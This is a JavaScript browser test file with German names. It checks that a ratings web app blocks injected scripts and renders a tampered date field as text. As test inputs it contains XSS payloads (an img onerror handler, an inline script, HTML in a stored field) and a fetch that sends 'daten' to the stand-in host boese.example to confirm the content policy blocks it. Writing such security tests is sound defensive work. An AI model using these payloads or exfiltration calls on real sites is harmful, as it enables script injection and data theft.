import test, { before, after } from 'node:test';
import assert from 'node:assert/strict';
import { starten, alsPerson } from './hilfe.js';

let t; before(async () => { t = await starten(); }); after(() => t.ende());
test('eingeschleuste Skripte laufen nicht, Daten gehen nur an erlaubte Dienste', async () => {
  const s = await t.seite(); await alsPerson(s, t.url);
  const r = await s.evaluate(async () => {
    const e = document.createElement('div'); e.innerHTML = '<img src="nix" onerror="window.boese=1">'; document.body.append(e);
    const sk = document.createElement('script'); sk.textContent = 'window.boese=2'; document.body.append(sk);
    let fremd = 'erlaubt'; const gesperrt = new Promise(ok => { document.addEventListener('securitypolicyviolation', v => { if (v.blockedURI.includes('boese.example')) ok('gesperrt'); }); setTimeout(ok, 1500, 'erlaubt'); });
    fetch('https://boese.example/?daten').catch(() => {}); fremd = await gesperrt;
    return { boese: window.boese ?? 'lief nicht', fremd };
  });
  assert.deepEqual(r, { boese: 'lief nicht', fremd: 'gesperrt' });
});
test('manipuliertes Datum bleibt Text', async () => {
  const s = await t.seite(); await alsPerson(s, t.url);
  await s.evaluate(async () => {
    const { storeLokal } = await import('./js/store-lokal.js'); const { KATEGORIEN } = await import('./js/logik.js');
    storeLokal(localStorage).bewertungSpeichern({ id: 'd', ladenId: 'demo-1', personId: 'p-testi', werte: Object.fromEntries(KATEGORIEN.map(k => [k.id, 5])), preis: null, datum: '<u class=boese>x</u>', kommentar: '', erstellt: 1 });
  });
  await s.goto(t.url + '#/laden/demo-1'); await s.reload(); await s.getByRole('heading', { name: 'Besuche' }).waitFor();
  assert.equal(await s.locator('.boese').count(), 0);
});
